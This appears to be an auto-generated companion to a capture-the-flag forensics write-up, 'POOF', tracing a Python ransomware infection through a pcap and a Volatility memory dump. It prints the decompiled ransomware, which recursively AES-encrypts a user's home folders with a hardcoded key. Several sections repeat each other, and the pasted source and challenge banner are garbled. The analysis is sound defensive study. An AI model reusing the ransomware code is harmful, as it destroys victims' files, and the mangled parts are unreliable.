# POOF

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F19CEB098BAA7DA9`
> Repository: siunam321/CTF-Writeups
> Original path: HackTheBoo/Forensics/POOF/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HackTheBoo/Forensics/POOF/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `memory_forensics`
**Platform:** Unknown
**Difficulty:** 

## Description

In my company, we are developing a new python game for Halloween. I'm the leader of this project; thus, I want it to be unique. So I researched the most cutting-edge python libraries for game development until I stumbled upon a private game-dev discord server. One member suggested I try a new python library that provides enhanced game development capabilities. I was excited about it until I tried it. Quite simply, all my files are encrypted now. Thankfully I manage to capture the memory and the network traffic of my Linux server during the incident. Can you analyze it and help me recover my files? To get the flag, connect to the docker service and answer the questions. WARNING! Do not try to

## Concept

In my company, we are developing a new python game for Halloween. I'm the leader of this project; thus, I want it to be unique. So I researched the most cutting-edge python libraries for game development until I stumbled upon a private game-dev discord server. One member suggested I try a new python library that provides enhanced game development capabilities. I was excited about it until I tried it. Quite simply, all my files are encrypted now. Thankfully I manage to capture the memory and the network traffic of my Linux server during the incident. Can you analyze it and help me recover my files? To get the flag, connect to the docker service and answer the questions. WARNING! Do not try to

## Objective

Reproduce the documented solution for POOF and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Background
- Question 1
- Question 2
- Question 2 (command 2)

## Tools

netcat, python, strings, file, volatility, wireshark, docker, uncompyle6, pycryptodome

## Phases

### analysis: Background

In my company, we are developing a new python game for Halloween. I'm the leader of this project; thus, I want it to be unique. So I researched the most cutting-edge python libraries for game development until I stumbled upon a private game-dev discord server. One member suggested I try a new python library that provides enhanced game development capabilities. I was excited about it until I tried it. Quite simply, all my files are encrypted now. Thankfully I manage to capture the memory and the

Documented artifact:
┌──(root🌸siunam)-[~/ctf/HackTheBoo/Forensics/POOF]
└─# unzip forensics_poof.zip 
Archive:  forensics_poof.zip
  inflating: candy_dungeon.pdf.boo   
  inflating: mem.dmp                 
  inflating: poof_capture.pcap       
  inflating: Ubuntu_4.15.0-184-generic_profile.zip 

┌──(root🌸siunam)-[~/ctf/HackTheBoo/Forensics/POOF]
└─# file *              
candy_dungeon.pdf.boo:                 data
forensics_poof.zip:                    Zip archive data, at least v2.0 to extract, compression method=deflate
mem.dmp:                               ELF 64-bit LSB core file, x86-64, version 1 (SYSV)
poof_capture.pcap:                     pcap capture file, microsecond ts (little-endian) - version 2.4 (Ethernet, capture length 262144)
Ubuntu_4.15.0-184-generic_profile.zip: Zip archive data, at least v2.0 to extract, compression method=deflate

### analysis: Question 1

We can nc in to the docker IP! Looks like we need to do some malware analysis! In poof_capture.pcap, we can open it via WireShark: Let's filter all HTTP requests! The first GET request looks sussy! Let's follow HTTP stream! Found it! Question 1 answer: http://files.pypi-install.com/packages/a5/61/caf3af6d893b5cb8eae9a90a3054f370a92130863450e3299d742c7a65329d94/pygaming-dev-13.37.tar.gz

Documented artifact:
┌──(root🌸siunam)-[~/ctf/HackTheBoo/Forensics/POOF]
└─# nc {target_ip} 32661

+-----------+---------------------------------------------------------+
|   Title   |                       Description                       |
+-----------+---------------------------------------------------------+
| Downgrade |          During recent auditing, we noticed that        |
|           |     network authentication is not forced upon remote    |
|           |       connections to our Windows 2012 server. That      |
|           |           led us to investigate our system for          |
|           |  suspicious logins further. Provided the server's event |
|           |       logs, can you find any suspicious successful      |
|           |                          login?                         |
+-----------+---------------------------------------------------------+

Which is the malicious URL that the ransomware was downloaded from? (for example: http://maliciousdomain/example/file.extension)
>

**Expected:** ┌──(root🌸siunam)-[~/ctf/HackTheBoo/Forensics/POOF]
└─# wireshark poof_capture.pcap
...
Which is the malicious URL that the ransomware was downloaded from? (for example: http://maliciousdomain/example/file.extension)
> http://files.pypi-install.com/packages/a5/61/caf3af6d893b5cb8eae9a90a3054f370a92130863450e3299d742c7a65329d94/pygaming-dev-13.37.tar.gz
[+] Correct!

### analysis: Question 2

Next, we can use volatility to investigate the memory! (Note: I'm using Volatility python 2 version.) Create custom profile: Verify the profile is created: Check the banner: Dump all the processes: The ./configure looks sussy! Question 2 answer: configure

Documented artifact:
What is the name of the malicious process? (for example: malicious)
>

**Expected:** ┌──(root🌸siunam)-[~/ctf/HackTheBoo/Forensics/POOF]
└─# cp Ubuntu_4.15.0-184-generic_profile.zip /opt/volatility/volatility/plugins/overlays/linux/
...
┌──(root🌸siunam)-[~/ctf/HackTheBoo/Forensics/POOF]
└─# python2 /opt/volatility/vol.py -f mem.dmp linux_psaux --profile=LinuxUbuntu_4_15_0-184-generic_profilex64 
Volatility Foundation Volatility Framework 2.6.1
Pid    Uid    Gid    Arguments                                                       
[...]
1312   1000   1000   -bash                                                           
1340   1000   1000   ./configure                                                     
1341   1000   1000   ./configure
...
What is the name of the malicious process? (for example: malicious)

> configure
[+] Correct!

### analysis: Question 2 (command 2)

Next, we can use volatility to investigate the memory! (Note: I'm using Volatility python 2 version.) Create custom profile: Verify the profile is created: Check the banner: Dump all the processes: The ./configure looks sussy! Question 2 answer: configure

Documented artifact:
┌──(root🌸siunam)-[~/ctf/HackTheBoo/Forensics/POOF]
└─# python2 /opt/volatility/vol.py --info | grep Ubuntu
Volatility Foundation Volatility Framework 2.6.1
LinuxUbuntu_4_15_0-184-generic_profilex64 - A Profile for Linux Ubuntu_4.15.0-184-generic_profile x64

**Expected:** ┌──(root🌸siunam)-[~/ctf/HackTheBoo/Forensics/POOF]
└─# cp Ubuntu_4.15.0-184-generic_profile.zip /opt/volatility/volatility/plugins/overlays/linux/
...
┌──(root🌸siunam)-[~/ctf/HackTheBoo/Forensics/POOF]
└─# python2 /opt/volatility/vol.py -f mem.dmp linux_psaux --profile=LinuxUbuntu_4_15_0-184-generic_profilex64 
Volatility Foundation Volatility Framework 2.6.1
Pid    Uid    Gid    Arguments                                                       
[...]
1312   1000   1000   -bash                                                           
1340   1000   1000   ./configure                                                     
1341   1000   1000   ./configure
...
What is the name of the malicious process? (for example: malicious)

> configure
[+] Correct!

### analysis: Question 2 (command 3)

Next, we can use volatility to investigate the memory! (Note: I'm using Volatility python 2 version.) Create custom profile: Verify the profile is created: Check the banner: Dump all the processes: The ./configure looks sussy! Question 2 answer: configure

Documented artifact:
┌──(root🌸siunam)-[~/ctf/HackTheBoo/Forensics/POOF]
└─# python2 /opt/volatility/vol.py -f mem.dmp linux_banner --profile=LinuxUbuntu_4_15_0-184-generic_profilex64
Volatility Foundation Volatility Framework 2.6.1
Linux version 4.15.0-184-generic (buildd@lcy02-amd64-006) (gcc version 7.5.0 (Ubuntu 7.5.0-3ubuntu1~18.04)) #194-Ubuntu SMP Thu Jun 2 18:54:48 UTC 2022 (Ubuntu 4.15.0-184.194-generic 4.15.18)

**Expected:** ┌──(root🌸siunam)-[~/ctf/HackTheBoo/Forensics/POOF]
└─# cp Ubuntu_4.15.0-184-generic_profile.zip /opt/volatility/volatility/plugins/overlays/linux/
...
┌──(root🌸siunam)-[~/ctf/HackTheBoo/Forensics/POOF]
└─# python2 /opt/volatility/vol.py -f mem.dmp linux_psaux --profile=LinuxUbuntu_4_15_0-184-generic_profilex64 
Volatility Foundation Volatility Framework 2.6.1
Pid    Uid    Gid    Arguments                                                       
[...]
1312   1000   1000   -bash                                                           
1340   1000   1000   ./configure                                                     
1341   1000   1000   ./configure
...
What is the name of the malicious process? (for example: malicious)

> configure
[+] Correct!

### analysis: Question 3

Lists files referenced by the filesystem cache: The configure malware is in /home/developer/Documents/halloween_python_game/pygaming-dev-13.37/configure. Recovers the entire cached file system from memory: But it's wrong... The reason why it's wrong is because we're looking at the wrong file. Let's take a step back. We can use linux_elfs to find ELF binaries in process mappings: Hmm... This looks like the shared libraries to encrypt all the files. But none of them all correct... Let's take a ste

Documented artifact:
Provide the md5sum of the ransomware file.
>

**Expected:** ┌──(root🌸siunam)-[~/ctf/HackTheBoo/Forensics/POOF]
└─# python2 /opt/volatility/vol.py -f mem.dmp linux_enumerate_files --profile=LinuxUbuntu_4_15_0-184-generic_profilex64
[...]
0xffff9d00bc4d8dc0                    268276 /home/developer/Documents
0xffff9d00bc4dcdf8                    268279 /home/developer/Documents/halloween_python_game
0xffff9d00bc4dbcd8                    268280 /home/developer/Documents/halloween_python_game/candy_dungeon.pdf.boo
0xffff9d00bc4df038                    268290 /home/developer/Documents/halloween_python_game/pygaming-dev-13.37.tar.gz.boo
0xffff9d00bc4debf0                    268285 /home/developer/Documents/halloween_python_game/game.py.boo
0xffff9d00bc4da770                    268291 /home/developer/Documents/halloween_python_game/pygaming-dev-13.37
               0x0 ------------------------- /home/developer/Documents/halloween_python_game/pygaming-dev-13.37/configure?6222983
0xffff9d00bc4de7a8                    268292 /home/developer/Documents/hal
...
┌──(root🌸siunam)-[~/…/developer/Documents/halloween_python_game/pygaming-dev-13.37]
└─# md5sum configure 
c6bc2b3d16cbbc7e9d7304e71ae6f0e6  configure
...
> c6bc2b3d16cbbc7e9d7304e71ae6f0e6
[-] Wr

### analysis: Question 3 (command 2)

Lists files referenced by the filesystem cache: The configure malware is in /home/developer/Documents/halloween_python_game/pygaming-dev-13.37/configure. Recovers the entire cached file system from memory: But it's wrong... The reason why it's wrong is because we're looking at the wrong file. Let's take a step back. We can use linux_elfs to find ELF binaries in process mappings: Hmm... This looks like the shared libraries to encrypt all the files. But none of them all correct... Let's take a ste

Documented artifact:
┌──(root🌸siunam)-[~/ctf/HackTheBoo/Forensics/POOF]
└─# python2 /opt/volatility/vol.py -f mem.dmp linux_recover_filesystem --dump-dir=dump/ --profile=LinuxUbuntu_4_15_0-184-generic_profilex64

**Expected:** ┌──(root🌸siunam)-[~/ctf/HackTheBoo/Forensics/POOF]
└─# python2 /opt/volatility/vol.py -f mem.dmp linux_enumerate_files --profile=LinuxUbuntu_4_15_0-184-generic_profilex64
[...]
0xffff9d00bc4d8dc0                    268276 /home/developer/Documents
0xffff9d00bc4dcdf8                    268279 /home/developer/Documents/halloween_python_game
0xffff9d00bc4dbcd8                    268280 /home/developer/Documents/halloween_python_game/candy_dungeon.pdf.boo
0xffff9d00bc4df038                    268290 /home/developer/Documents/halloween_python_game/pygaming-dev-13.37.tar.gz.boo
0xffff9d00bc4debf0                    268285 /home/developer/Documents/halloween_python_game/game.py.boo
0xffff9d00bc4da770                    268291 /home/developer/Documents/halloween_python_game/pygaming-dev-13.37
               0x0 ------------------------- /home/developer/Documents/halloween_python_game/pygaming-dev-13.37/configure?6222983
0xffff9d00bc4de7a8                    268292 /home/developer/Documents/hal
...
┌──(root🌸siunam)-[~/…/developer/Documents/halloween_python_game/pygaming-dev-13.37]
└─# md5sum configure 
c6bc2b3d16cbbc7e9d7304e71ae6f0e6  configure
...
> c6bc2b3d16cbbc7e9d7304e71ae6f0e6
[-] Wr

### analysis: Question 4

Let's reverse engineer that ransomware via strings! Answer: python

Documented artifact:
Which programming language was used to develop the ransomware? (for example: nim)
>

**Expected:** ┌──(root🌸siunam)-[~/…/HackTheBoo/Forensics/POOF/pygaming-dev-13.37]
└─# strings configure
[...]
%s%c%s.py
[...]
...
Which programming language was used to develop the ransomware? (for example: nim)
> python
[+] Correct!

### analysis: Question 5

Hmm... This is a compiled python executable, but it's an ELF executable?? After I fumbling around, I found that we can decompile python ELF exectuable, to pyc, to py! According to HackTricks, we can decompile ELF executable to pyc: pyinstxtractor GitHub repository Then, we can decompile the pyc to py: Since my uncompyle6 is kinda broken, I'll use an online tool to decompile it: In the function mv18jiVh6TJI9lzY, it's using AES to encrypt data: Answer: mv18jiVh6TJI9lzY

Documented artifact:
After decompiling the ransomware, what is the name of the function used for encryption? (for example: encryption)
>

**Expected:** ┌──(root🌸siunam)-[~/…/HackTheBoo/Forensics/POOF/pygaming-dev-13.37]
└─# python /opt/pyinstxtractor/pyinstxtractor.py configure 
[+] Processing configure
[+] Pyinstaller version: 2.1+
[+] Python version: 3.6
[+] Length of package: 7448630 bytes
[+] Found 79 files in CArchive
[+] Beginning extraction...please standby
[+] Possible entry point: pyiboot01_bootstrap.pyc
[+] Possible entry point: pyi_rth_subprocess.pyc
[+] Possible entry point: pyi_rth_pkgutil.pyc
[+] Possible entry point: pyi_rth_inspect.pyc
[+] Possible entry point: configure.pyc
[!] Warning: This script is running in a different Python version than the one used to build the executable.
[!] Please run this script in Python 3.6 to prevent extraction errors during unmarshalling
[!] Skipping pyz extraction
[+] Successfully extracted pyinstaller archive: configure

You can now use a python decompiler on the pyc files within the extracted directory
                                                                                 
...
After decompiling the ransomware, what is the name of the function used for encryption? (for example: encryption)

> mv18jiVh6TJI9lzY
[+] Correct!

### analysis: Question 5 (command 2)

Hmm... This is a compiled python executable, but it's an ELF executable?? After I fumbling around, I found that we can decompile python ELF exectuable, to pyc, to py! According to HackTricks, we can decompile ELF executable to pyc: pyinstxtractor GitHub repository Then, we can decompile the pyc to py: Since my uncompyle6 is kinda broken, I'll use an online tool to decompile it: In the function mv18jiVh6TJI9lzY, it's using AES to encrypt data: Answer: mv18jiVh6TJI9lzY

Documented artifact:
┌──(root🌸siunam)-[~/…/HackTheBoo/Forensics/POOF/pygaming-dev-13.37]
└─# uncompyle6 -h
I don't know about Python version '3.10.7' yet.
Python versions 3.9 and greater are not supported.

**Expected:** ┌──(root🌸siunam)-[~/…/HackTheBoo/Forensics/POOF/pygaming-dev-13.37]
└─# python /opt/pyinstxtractor/pyinstxtractor.py configure 
[+] Processing configure
[+] Pyinstaller version: 2.1+
[+] Python version: 3.6
[+] Length of package: 7448630 bytes
[+] Found 79 files in CArchive
[+] Beginning extraction...please standby
[+] Possible entry point: pyiboot01_bootstrap.pyc
[+] Possible entry point: pyi_rth_subprocess.pyc
[+] Possible entry point: pyi_rth_pkgutil.pyc
[+] Possible entry point: pyi_rth_inspect.pyc
[+] Possible entry point: configure.pyc
[!] Warning: This script is running in a different Python version than the one used to build the executable.
[!] Please run this script in Python 3.6 to prevent extraction errors during unmarshalling
[!] Skipping pyz extraction
[+] Successfully extracted pyinstaller archive: configure

You can now use a python decompiler on the pyc files within the extracted directory
                                                                                 
...
After decompiling the ransomware, what is the name of the function used for encryption? (for example: encryption)

> mv18jiVh6TJI9lzY
[+] Correct!

### analysis: Question 5 (command 3)

Hmm... This is a compiled python executable, but it's an ELF executable?? After I fumbling around, I found that we can decompile python ELF exectuable, to pyc, to py! According to HackTricks, we can decompile ELF executable to pyc: pyinstxtractor GitHub repository Then, we can decompile the pyc to py: Since my uncompyle6 is kinda broken, I'll use an online tool to decompile it: In the function mv18jiVh6TJI9lzY, it's using AES to encrypt data: Answer: mv18jiVh6TJI9lzY

```py
from Crypto.Cipher import AES
from sys import exit
import random, string, time, os

def Pkrr1fe0qmDD9nKx(filename: str, data: bytes) -> None:
    open(filename, 'wb').write(data)
    os.rename(filename, f"{filename}.boo")

def mv18jiVh6TJI9lzY(filename: str) -> None:
    data = open(filename, 'rb').read()
    key = 'vN0nb7ZshjAWiCzv'
    iv = 'ffTC776Wt59Qawe1'
    cipher = AES.new(key.encode('utf-8'), AES.MODE_CFB, iv)
    ct = cipher.encrypt(data)
    Pkrr1fe0qmDD9nKx(filename, ct)

def w7oVNKAyN8dlWJk() -> str:
    letters = string.ascii_lowercase + string.digits
    _id = ''.join(random.choice(letters) for i in range(32))
    return _id

def print_note() -> None:
    _id = w7oVNKAyN8dlWJk()
    banner = f"\n\nPippity poppity give me your property!\n\n\t   *                  ((((\n*            *        *  (((\n\t   *                (((      *\n  *   / \\        *     *(((    \n   __/___\\__  *          (((\n\t (O)  |         *     ((((\n*  ' list:
    filenames = []
    for filename in os.listdir(directory):
        result = os.path.join(directory, filename)
        if os.path.isfile(result):
            filenames.append(result)
        else:
            filenames.extend(yGN9pu2XkPTWyeBK(result))

    return filenames

def main() -> None:
    username = os.getlogin()
    if username != 'developer13371337':
        exit(1)
    directories = [f"/home/{username}/Downloads",
     f"/home/{username}/Documents",
     f"/home/{username}/Desktop"]
    for directory in directories:
        if os.path.exists(directory):
            files = yGN9pu2XkPTWyeBK(directory)
            for fil in files:
                try:
                    mv18jiVh6TJI9lzY(fil)
                except Exception as e:
                    pass

    print_note()

if __name__ == '__main__':
    main()
```

**Expected:** ┌──(root🌸siunam)-[~/…/HackTheBoo/Forensics/POOF/pygaming-dev-13.37]
└─# python /opt/pyinstxtractor/pyinstxtractor.py configure 
[+] Processing configure
[+] Pyinstaller version: 2.1+
[+] Python version: 3.6
[+] Length of package: 7448630 bytes
[+] Found 79 files in CArchive
[+] Beginning extraction...please standby
[+] Possible entry point: pyiboot01_bootstrap.pyc
[+] Possible entry point: pyi_rth_subprocess.pyc
[+] Possible entry point: pyi_rth_pkgutil.pyc
[+] Possible entry point: pyi_rth_inspect.pyc
[+] Possible entry point: configure.pyc
[!] Warning: This script is running in a different Python version than the one used to build the executable.
[!] Please run this script in Python 3.6 to prevent extraction errors during unmarshalling
[!] Skipping pyz extraction
[+] Successfully extracted pyinstaller archive: configure

You can now use a python decompiler on the pyc files within the extracted directory
                                                                                 
...
After decompiling the ransomware, what is the name of the function used for encryption? (for example: encryption)

> mv18jiVh6TJI9lzY
[+] Correct!

### analysis: Question 6

Now, we have to decrypt the given file, which is the candy_dungeon.pdf.boo. To do so, I'll: Find the encryption key: In the function print_note, it tells us how to decrypt the file: The encryption keys are hardcoded in function mv18jiVh6TJI9lzY: Backup the encrypted file: Write a decryption script: (Source: PyCryptodome and StackOverflow) Output: Let's open this PDF! We successfully decrypted the file! Let's md5sum this file and submit it! Answer: 3bc9f072f5a7ed4620f57e6aa8d7e1a1 Finally got the

Documented artifact:
Decrypt the given file, and provide its md5sum.
>

**Expected:** To decrypt your files, you need the private key that only we possess.
...
┌──(root🌸siunam)-[~/ctf/HackTheBoo/Forensics/POOF]
└─# cp candy_dungeon.pdf.boo candy_dungeon.pdf.boo.bak
...
┌──(root🌸siunam)-[~/ctf/HackTheBoo/Forensics/POOF]
└─# evince decrypted.pdf
...
┌──(root🌸siunam)-[~/ctf/HackTheBoo/Forensics/POOF]
└─# md5sum decrypted.pdf
3bc9f072f5a7ed4620f57e6aa8d7e1a1  decrypted.pdf
...
Decrypt the given file, and provide its md5sum.

> 3bc9f072f5a7ed4620f57e6aa8d7e1a1
[+] Correct!

[+] Here is the flag: <REDACTED_FLAG>

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `HackTheBoo/Forensics/POOF/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HackTheBoo/Forensics/POOF/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
